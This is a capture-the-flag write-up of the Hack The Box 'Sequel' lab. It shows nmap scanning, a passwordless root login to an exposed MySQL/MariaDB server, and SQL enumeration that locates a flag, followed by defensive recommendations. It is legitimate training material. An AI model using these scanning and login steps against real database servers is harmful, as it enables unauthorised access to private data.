
# Sequel

## Machine Information

| Field | Details |
|---|---|
| Platform | Hack The Box |
| Category | Starting Point |
| Difficulty | Easy |
| Operating System | Linux |
| Main Service | MySQL / MariaDB |
| Port | 3306 |

## Objective

Identify and exploit a misconfigured MySQL service that allows passwordless access to the database server.

## Enumeration

### 1. Connectivity Test

Verified that the target machine was reachable using ping.

```bash
ping -c 4 10.129.161.254
```

### 2. Port Scanning

Identified the MySQL service running on port 3306.

```bash
nmap -Pn -p 3306 -sV 10.129.161.254
```

**Finding:** Port 3306/tcp was open.

### 3. MySQL Connection

Connected to the database server using the root account without providing a password.

```bash
mysql -u root -h 10.129.161.254 -P 3306 --skip-ssl
```

**Finding:** Successful passwordless root access.

## Database Enumeration

### 4. Identify Databases

```sql
SHOW DATABASES;
```

Identified the `htb` database.

### 5. Select Database

```sql
USE htb;
```

### 6. Identify Tables

```sql
SHOW TABLES;
```

Discovered two tables:

- `config`
- `users`

### 7. Inspect Table Structure

```sql
DESCRIBE config;
DESCRIBE users;
```

The `config` table contained the columns `id`, `name`, and `value`.

### 8. Retrieve Configuration Data

```sql
SELECT * FROM config;
```

Identified an entry with the name `flag`.

The flag value is not disclosed in this public report.

## Key Findings

- MySQL service exposed on port 3306.
- Passwordless root database authentication.
- Access to the `htb` database.
- Configuration data containing the flag entry.

## Security Impact

Improperly configured database authentication can expose sensitive information and potentially compromise the database server.

## Defensive Recommendations

- Disable passwordless database authentication.
- Use strong passwords and least-privilege accounts.
- Restrict MySQL access to trusted hosts.
- Avoid exposing database services to untrusted networks.
- Monitor database authentication attempts.
- Review database permissions regularly.

## Screenshots

### 1. MariaDB Connection and Version

![MariaDB Version](images/01-mariadb-version.png)

### 2. Available Databases

![Available Databases](images/02-databases.png)

### 3. Table Structure

![Table Structure](images/03-table-structure.png)

### 4. Configuration Table

![Configuration Table](images/04-config-table.png)

### 5. Completion Badge

![Sequel Completion Badge](images/05-completion-badge.png)

## Conclusion

Successfully completed the Sequel Starting Point machine by identifying a misconfigured MySQL service, gaining passwordless root access, and enumerating the database to locate the flag.

**Skills Practiced:** Nmap, MySQL, MariaDB, SQL, Database Enumeration, Linux.
